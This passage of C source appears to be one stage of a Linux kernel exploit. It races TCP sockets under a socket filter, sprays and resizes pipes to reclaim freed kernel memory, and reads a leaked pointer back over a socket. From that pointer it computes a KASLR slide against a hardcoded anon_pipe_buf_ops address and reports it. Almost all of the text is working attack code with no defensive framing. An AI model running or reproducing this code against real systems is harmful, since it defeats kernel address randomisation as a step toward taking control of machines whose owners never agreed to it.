		       q_lane.connect_start_ns ? (long long)(q_lane.connect_start_ns - armed_seen_ns) : -1LL,
		       v_lane.connect_return_ns ? (long long)(v_lane.connect_return_ns - armed_seen_ns) : -1LL,
		       q_lane.connect_return_ns ? (long long)(q_lane.connect_return_ns - armed_seen_ns) : -1LL,
		       old.done_ns ? (long long)(old.done_ns - armed_seen_ns) : -1LL,
		       (long long)(lanes_done_ns - armed_seen_ns));
		fflush(stdout);
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0)
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0)
				distinct_quarantine(
					"old child-purge completion failed", false);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after != 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		usable_gate = root_gate;
		printf("GATE %u ooo_after=%u rmem=%u backlog=%u root=%d\n",
		       attempt, victim_ooo_after, victim_rmem, victim_backlog,
		       (int)root_gate);
		fflush(stdout);
		if (!usable_gate) {
			goto safe_round_done;
		}

		result->hazardous = true;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		result->old_fd = old.fd;
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		return 0;

safe_round_done:
		if (info_error != 0)
			printf("ROUND %u info_error=%d morphed=%d\n", attempt,
			       info_error, (int)morphed);
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS)
				distinct_quarantine("retained-round array exhausted",
						    false);
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
			result->held[held].old_fd = old.fd;
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
		if (old_started && old.fd >= 0)
			close(old.fd);
	}
	return stopping() ? ETIMEDOUT : EAGAIN;
}



/* ---- P1 leak additions: 从 ubuntu.c 移植（行号见注释） ---- */
#include <sys/resource.h>
#include <sys/ioctl.h>

#define PIPE_FILL_LEN 8193U
#define EXPECTED_PIPE_CAPACITY 65536
#define MAX_PIPE_COUNT 768U
#define FD_RESERVE 48U
#define RETRANSMIT_TIMEOUT_MS 5000U
#define DISTINCT_ANON_PIPE_BUF_OPS UINT64_C(0xffffffc0812c09c8)
#define DISTINCT_KASLR_ALIGN UINT64_C(0x200000)
#define DISTINCT_KASLR_MAX UINT64_C(0x10000000000)
#define DISTINCT_FULL_PORT_SLOTS 13U

static unsigned int g_port_bias;

struct pair {
	int tx;
	int rx;
};

struct distinct_aux_arg {
	struct pair *pair;
	atomic_int ready;
	atomic_int phase;
	atomic_int b_done;
	atomic_int release;
	atomic_int error;
	int cpu;
};

static int detach_filter(int descriptor)
{
	int zero = 0;

	if (setsockopt(descriptor, SOL_SOCKET, SO_DETACH_FILTER, &zero,
		       sizeof(zero)) != 0)
		return errno;
	return 0;
}

static int accept_until(int listener, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int descriptor = accept4(listener, NULL, NULL,
					 SOCK_NONBLOCK | SOCK_CLOEXEC);

		if (descriptor >= 0)
			return descriptor;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return -ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd descriptor = { .fd = listener, .events = POLLIN };
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int accepted;

		if (interrupted != 0 || now >= deadline_ns)
			return -ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		if (result == 0)
			return -ETIMEDOUT;
		accepted = accept4(listener, NULL, NULL,
				   SOCK_NONBLOCK | SOCK_CLOEXEC);
		if (accepted >= 0)
			return accepted;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
	}
}

static int make_listener(const struct sock_filter *filter, bool deferred,
			 struct sockaddr_in *bound_address)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(*bound_address);
	int descriptor;
	int error_number;
	int one = 1;

	descriptor = socket(AF_INET,
			    SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return -errno;
	if (setsockopt(descriptor, SOL_SOCKET, SO_REUSEADDR, &one,
		       sizeof(one)) != 0 ||
	    setsockopt(descriptor, IPPROTO_TCP, TCP_NODELAY, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	if (deferred &&
	    setsockopt(descriptor, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(descriptor, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(descriptor, 64) != 0) {
		error_number = errno;
		goto failure;
	}
	if (filter != NULL) {
		error_number = attach_hot_filter(descriptor, filter);
		if (error_number != 0)
			goto failure;
	}
	if (getsockname(descriptor, (struct sockaddr *)bound_address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	return descriptor;

failure:
	close(descriptor);
	return -error_number;
}

static int make_aux_pair(const struct sock_filter *filter, struct pair *pair)
{
	struct sockaddr_in address;
	int listener;
	int error_number;
	int accepted;

	pair->tx = -1;
	pair->rx = -1;
	listener = make_listener(NULL, false, &address);
	if (listener < 0)
		return -listener;
	pair->tx = socket(AF_INET,
			  SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (pair->tx < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(pair->tx, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		goto failure;
	}
	pair->rx = accepted;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = attach_hot_filter(pair->rx, filter);
	if (error_number != 0)
		goto failure;
	close(listener);
	return 0;

failure:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	close(listener);
	pair->rx = -1;
	pair->tx = -1;
	return error_number;
}

static int wait_for_queued_bytes(int descriptor, int required,
				 uint64_t deadline_ns, int *last_value)
{
	for (;;) {
		int queued = 0;

		if (ioctl(descriptor, FIONREAD, &queued) != 0)
			return errno;
		*last_value = queued;
		if (queued >= required)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static int consume_exact(int descriptor, size_t length)
{
	unsigned char buffer[LOST_LEN];
	size_t offset = 0;

	if (length > sizeof(buffer))
		return EINVAL;
	while (offset < length) {
		ssize_t received = recv(descriptor, buffer + offset,
					length - offset, MSG_DONTWAIT);

		if (received > 0) {
			offset += (size_t)received;
			continue;
		}
		if (received < 0 && errno == EINTR)
			continue;
		return received < 0 ? errno : ECONNRESET;
	}
	return 0;
}

static int wait_for_all_acked(int descriptor, uint64_t deadline_ns,
			      unsigned int *last_unacked)
{
	for (;;) {
		struct tcp_info information;
		socklen_t size = sizeof(information);

		memset(&information, 0, sizeof(information));
		if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
			       &size) != 0)
			return errno;
		*last_unacked = information.tcpi_unacked;
		if (information.tcpi_unacked == 0)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static unsigned int pipe_budget_from_rlimit(void)
{
	struct rlimit limit;
	uint64_t descriptors;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return 0;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		if (setrlimit(RLIMIT_NOFILE, &limit) != 0)
			return 0;
	}
	descriptors = limit.rlim_cur == RLIM_INFINITY ?
		UINT64_C(1000000) : (uint64_t)limit.rlim_cur;
	if (descriptors <= FD_RESERVE)
		return 0;
	descriptors = (descriptors - FD_RESERVE) / 2U;
	if (descriptors > MAX_PIPE_COUNT)
		descriptors = MAX_PIPE_COUNT;
	return (unsigned int)descriptors;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int requested)
{
	unsigned int made = 0;

	while (made < requested && !stopping()) {
		int capacity;

		if (pipe2(pipes[made], O_CLOEXEC) != 0)
			break;
		capacity = fcntl(pipes[made][1], F_GETPIPE_SZ);
		if (capacity != EXPECTED_PIPE_CAPACITY) {
			close(pipes[made][0]);
			close(pipes[made][1]);
			break;
		}
		made++;
	}
	return made;
}

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
	static unsigned char data[PIPE_FILL_LEN];
	unsigned int filled = 0;
	unsigned int i;

	memset(data, 'Q', sizeof(data));
	for (i = 0; i < made && !stopping(); i++) {
		size_t offset = 0;

		while (offset < sizeof(data)) {
			ssize_t written = write(pipes[i][1], data + offset,
						sizeof(data) - offset);

			if (written > 0) {
				offset += (size_t)written;
				continue;
			}
			if (written < 0 && errno == EINTR && !stopping())
				continue;
			break;
		}
		if (offset != sizeof(data))
			break;
		filled++;
	}
	return filled;
}

#define FULL_LEAK_MAX_STAGES 8U
#define FULL_FINAL_MAX_STAGES 5U
#define FULL_GATE_ATTEMPTS_PER_STAGE 1U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS ((FULL_GUARD_COUNT + 63U) / 64U)
#define FULL_QUEUE_COUNT 40U
#define FULL_MESSAGES_PER_QUEUE 32U
#define FULL_QUEUES_PER_CPU 10U
#define FULL_MESSAGES_PER_CPU 308U
#define FULL_MESSAGE_TEXT_SIZE 464U
#define FULL_LEAK_LOST_SIZE 80U
#define FULL_LEAK_PIPE_COUNT 384U
#define FULL_LEAK_PIPE_SIZE 131072U
#define FULL_LEAK_RETIRED_PIPE_SIZE 16384

static unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

struct full_socket_pair {
	int tx;
	int rx;
};

struct full_leak_stage {
	struct pair aux;
	struct distinct_aux_arg aux_argument;
	struct distinct_race_result race;
	pthread_t aux_thread;
	int (*pipes)[2];
	unsigned int pipes_made;
	unsigned int pipes_resized;
	unsigned int pipes_filled;
	unsigned int pipes_retired;
	bool aux_started;
	bool aux_joined;
	bool gate;
	bool candidate_valid;
};

static void full_init_race_result(struct distinct_race_result *race)
{
	memset(race, 0, sizeof(*race));
	race->victim_fd = -1;
	race->q_fd = -1;
	race->old_fd = -1;
}

static void full_init_leak_stage(struct full_leak_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	stage->aux.tx = -1;
	stage->aux.rx = -1;
	full_init_race_result(&stage->race);
	atomic_init(&stage->aux_argument.ready, 0);
	atomic_init(&stage->aux_argument.phase, 0);
	atomic_init(&stage->aux_argument.b_done, 0);
	atomic_init(&stage->aux_argument.release, 0);
	atomic_init(&stage->aux_argument.error, 0);
	stage->aux_argument.pair = &stage->aux;
}

static uint16_t full_stage_port_offset(bool final_stage, unsigned int index)
{
	unsigned int slot = final_stage ? index + FULL_LEAK_MAX_STAGES : index;

	return (uint16_t)(slot * 32U);
}

static void *full_leak_aux_thread(void *opaque)
{
	struct distinct_aux_arg *argument = opaque;
	unsigned char lost[FULL_LEAK_LOST_SIZE];
	unsigned char behind[OOO_LEN];
	unsigned char byte;
	int error_number;
	int phase;

	(void)pthread_setname_np(pthread_self(), "full-leak-aux");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto preparation_failure;
	memset(lost, 'L', sizeof(lost));
	memset(behind, 'B', sizeof(behind));
	error_number = send_once(argument->pair->tx, lost, sizeof(lost));
	if (error_number != 0)
		goto preparation_failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase != 0)
			break;
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 0);
	}
	if (phase < 0) {
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	error_number = send_once(argument->pair->tx, behind, sizeof(behind));
	if (error_number == 0)
		(void)recv(argument->pair->rx, &byte, sizeof(byte),
			   MSG_PEEK | MSG_DONTWAIT);
	else
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	while (atomic_load_explicit(&argument->release,
				    memory_order_acquire) == 0)
		(void)distinct_futex_wait(&argument->release, 0);
	return NULL;

preparation_failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	return NULL;
}

static unsigned int full_resize_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int resized = 0;
	unsigned int i;

	for (i = 0; i < made && !stopping(); i++) {
		int size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				 FULL_LEAK_PIPE_SIZE);

		if (size != FULL_LEAK_PIPE_SIZE)
			break;
		resized++;
	}
	return resized;
}

static unsigned int full_retire_failed_leak_pipes(int (*pipes)[2],
						  unsigned int made)
{
	unsigned int retired = 0;
	unsigned int i;

	for (i = 0; i < made; i++) {
		int size;

		do {
			size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				     FULL_LEAK_RETIRED_PIPE_SIZE);
		} while (size < 0 && errno == EINTR);
		if (size == FULL_LEAK_RETIRED_PIPE_SIZE)
			retired++;
	}
	return retired;
}

static unsigned int full_close_retired_leak_pipes(
	struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	unsigned int i;
	unsigned int endpoint;

	for (i = 0; i < stage->pipes_made; i++) {
		for (endpoint = 0; endpoint < 2U; endpoint++) {
			if (stage->pipes[i][endpoint] < 0)
				continue;
			if (close(stage->pipes[i][endpoint]) != 0)
				distinct_quarantine("retired leak pipe close failed",
						    false);
			stage->pipes[i][endpoint] = -1;
			closed++;
		}
	}
	free(stage->pipes);
	stage->pipes = NULL;
	return closed;
}

static int full_scan_leak_payload(int descriptor, uint64_t *candidate)
{
	unsigned char data[OOO_LEN];
	uint64_t words[3] = { 0, 0, 0 };
	ssize_t received;

	memset(data, 0, sizeof(data));
	received = recv(descriptor, data, sizeof(data),
			MSG_PEEK | MSG_DONTWAIT);
	if (received < 0)
		return errno;
	if (received < (ssize_t)sizeof(words))
		return ENODATA;
	memcpy(words, data, sizeof(words));
	*candidate = words[2];
	return 0;
}

static bool full_add_slide(uint64_t base, uint64_t slide, uint64_t *value)
{
	if (slide >= DISTINCT_KASLR_MAX || UINT64_MAX - base < slide)
		return false;
	*value = base + slide;
	return (*value >> 48) == UINT64_C(0xffff);
}

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t displacement;

	if (leaked_ops < DISTINCT_ANON_PIPE_BUF_OPS)
		return false;
	displacement = leaked_ops - DISTINCT_ANON_PIPE_BUF_OPS;
	if (displacement >= DISTINCT_KASLR_MAX ||
	    (displacement & (DISTINCT_KASLR_ALIGN - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

static void full_cleanup_safe_leak_gate_miss(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	int thread_error;

	atomic_store_explicit(&stage->aux_argument.phase, -1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("safe leak-miss aux join failed", false);
	stage->aux_joined = true;
	if (stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		closed++;
	}
	if (stage->aux.rx >= 0) {
		(void)close(stage->aux.rx);
		stage->aux.rx = -1;
		closed++;
	}
}

static bool full_run_leak_stage(struct full_leak_stage *stage,
				unsigned int stage_index,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu,
				int q_cpu,
				uint64_t *validated_slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	uint64_t candidate = 0;
	unsigned int aux_ooo = 0;
	unsigned int fd_budget;
	unsigned int unacked = UINT_MAX;
	unsigned int i;
	int queued = 0;
	int error_number;
	int thread_error;

	full_init_leak_stage(stage);
	stage->aux_argument.cpu = q_cpu;
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.delay_us = full_leak_delay_us[stage_index];
	config.port_offset = (unsigned int)full_stage_port_offset(false, stage_index) + g_port_bias;

	error_number = make_aux_pair(filter, &stage->aux);
	if (error_number != 0)
		distinct_quarantine("leak aux pair allocation failed", false);
	thread_error = pthread_create(&stage->aux_thread, NULL,
				      full_leak_aux_thread,
				      &stage->aux_argument);
	if (thread_error != 0)
		distinct_quarantine("leak aux thread allocation failed", false);
	stage->aux_started = true;
	if (!distinct_wait_nonzero(&stage->aux_argument.ready,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L preparation failed", false);
	if (ioctl(stage->aux.rx, FIONREAD, &queued) != 0 || queued != 0)
		distinct_quarantine("leak aux L filter state ambiguous", false);

	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		full_cleanup_safe_leak_gate_miss(stage);
		if (stopping())
			distinct_quarantine("deadline during leak gate", false);
		return false;
	}
	if (!stage->race.hazardous)
		distinct_quarantine("leak gate returned without hazardous root",
				    false);
	stage->gate = true;
	printf("DBG_GATE_OK\n");

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("leak Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("leak Q close failed", false);
	}
	stage->race.q_fd = -1;
	atomic_store_explicit(&stage->aux_argument.phase, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	(void)sched_yield();
	if (!distinct_wait_nonzero(&stage->aux_argument.b_done,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak B reclaim failed", false);
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("default pipe precreation failed", false);

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;

	error_number = read_ooo_packets(stage->aux.rx, &aux_ooo);
	printf("DBG_READ_OOO err=%d aux_ooo=%u\n", error_number, aux_ooo);

	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	error_number = wait_for_queued_bytes(
		stage->aux.rx, (int)(FULL_LEAK_LOST_SIZE + OOO_LEN),
		deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
	if (error_number != 0)
		distinct_quarantine("leak retransmit failed", false);
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	error_number = consume_exact(stage->aux.rx, FULL_LEAK_LOST_SIZE);
	if (error_number != 0)
		distinct_quarantine("leak L consume failed", false);
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);

	stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
						      stage->pipes_made);
	if (stage->pipes_resized != stage->pipes_made)
		distinct_quarantine("128KiB pipe ring resize failed", false);
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_made);
	printf("DBG_PIPES made=%u resized=%u filled=%u\n", stage->pipes_made, stage->pipes_resized, stage->pipes_filled);
	if (stage->pipes_filled != stage->pipes_made)
		distinct_quarantine("leak pipe spray allocation failed", false);

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	printf("DBG_SCAN err=%d candidate=%llx\n", error_number, (unsigned long long)candidate);
	if (error_number != 0) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("failed leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("failed leak pipe close incomplete",
					    false);
		return false;
	}
	printf("DBG_VALIDATE candidate=%llx\n", (unsigned long long)candidate);
	if (!distinct_validate_slide(candidate, validated_slide)) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("invalid leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("invalid leak pipe close incomplete",
					    false);
		return false;
	}
	stage->pipes_retired = full_retire_failed_leak_pipes(
		stage->pipes, stage->pipes_made);
	if (stage->pipes_retired != stage->pipes_made)
		distinct_quarantine("valid leak ring retirement incomplete",
				    false);
	{
		unsigned int retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);

		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
	}
	printf("DBG_SLIDE %llx\n", (unsigned long long)*validated_slide);
	stage->candidate_valid = true;
	return true;
}

int main(int argc, char **argv)
{
	struct distinct_config config;
	struct full_leak_stage leak_stages[FULL_LEAK_MAX_STAGES];
	struct sock_filter *filter;
	uint64_t slide = 0;
	unsigned int cpu_count;
	unsigned int stage_index;
	unsigned int max_stages = FULL_LEAK_MAX_STAGES;
	unsigned int delay_override = 0;
	int cpu_ring[4];
	int old_cpu, morph_cpu, v_cpu, q_cpu;

	setvbuf(stdout, NULL, _IOLBF, 0);
	install_signal_handlers();
	global_deadline_ns = monotonic_ns() +
		(uint64_t)GLOBAL_RUNTIME_SEC * UINT64_C(1000000000);
	alarm(GLOBAL_RUNTIME_SEC);
	printf("uid=%u euid=%u pid=%d\n", (unsigned)getuid(),
	       (unsigned)geteuid(), (int)getpid());

	memset(&config, 0, sizeof(config));
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.delay_us = DISTINCT_DEFAULT_DELAY_US;
	config.lead_ns = DISTINCT_DEFAULT_LEAD_NS;
	config.q_lag_ns = DISTINCT_DEFAULT_Q_LAG_NS;
	config.v_lag_ns = DISTINCT_DEFAULT_V_LAG_NS;
	config.x_divs = DISTINCT_DEFAULT_X_DIVS;
	config.port_offset = 0U;
	if (argc > 1)
		delay_override = (unsigned int)strtoul(argv[1], NULL, 0);
	if (argc > 2)
		max_stages = (unsigned int)strtoul(argv[2], NULL, 0);
	if (argc > 3)
		config.x_divs = (unsigned int)strtoul(argv[3], NULL, 0);
	if (argc > 4)
		g_port_bias = (unsigned int)strtoul(argv[4], NULL, 0);
	if (max_stages > FULL_LEAK_MAX_STAGES)
		max_stages = FULL_LEAK_MAX_STAGES;

	distinct_choose_cpus(&old_cpu, &morph_cpu, &v_cpu, &q_cpu, &cpu_count);
	printf("cpus=%u old=%d morph=%d v=%d q=%d\n", cpu_count, old_cpu,
	       morph_cpu, v_cpu, q_cpu);
	if (cpu_count < 4U) {
		printf("P1_REFUSE cpus=%u\n", cpu_count);
		return 1;
	}
	cpu_ring[0] = old_cpu;
	cpu_ring[1] = morph_cpu;
	cpu_ring[2] = v_cpu;
	cpu_ring[3] = q_cpu;

	filter = distinct_build_hot_filter(config.x_divs);
	if (filter == NULL) {
		perror("build hot filter");
		return 1;
	}
	memset(leak_stages, 0, sizeof(leak_stages));

	for (stage_index = 0; stage_index < max_stages; stage_index++) {
		unsigned int rotation = stage_index & 3U;
		int leak_old_cpu = cpu_ring[rotation];
		int leak_morph_cpu = cpu_ring[(rotation + 1U) & 3U];
		int leak_v_cpu = cpu_ring[(rotation + 2U) & 3U];
		int leak_q_cpu = cpu_ring[(rotation + 3U) & 3U];

		if (delay_override != 0)
			; /* 保持数组原样，仅本次用 override 调 delay */
		printf("LEAK_STAGE %u delay=%u\n", stage_index,
		       delay_override ? delay_override :
		       full_leak_delay_us[stage_index]);
		{
			unsigned int saved = full_leak_delay_us[stage_index];
			unsigned int use = delay_override ? delay_override : saved;

			/* full_run_leak_stage 用数组里的值；临时覆盖这一档 */
			*(unsigned int *)&full_leak_delay_us[stage_index] = use;
			if (full_run_leak_stage(&leak_stages[stage_index],
						stage_index, &config, filter,
						leak_old_cpu, leak_morph_cpu,
						leak_v_cpu, leak_q_cpu,
						&slide)) {
				printf("P1_SLIDE stage=%u slide=%llx\n",
				       stage_index,
				       (unsigned long long)slide);
				fflush(stdout);
				distinct_quarantine("p1 leak slide obtained", true);
			}
			*(unsigned int *)&full_leak_delay_us[stage_index] = saved;
		}
	}
	printf("P1_LEAK_FAIL error=all_exhausted\n");
	fflush(stdout);
	distinct_quarantine("all leak stages exhausted", false);
}
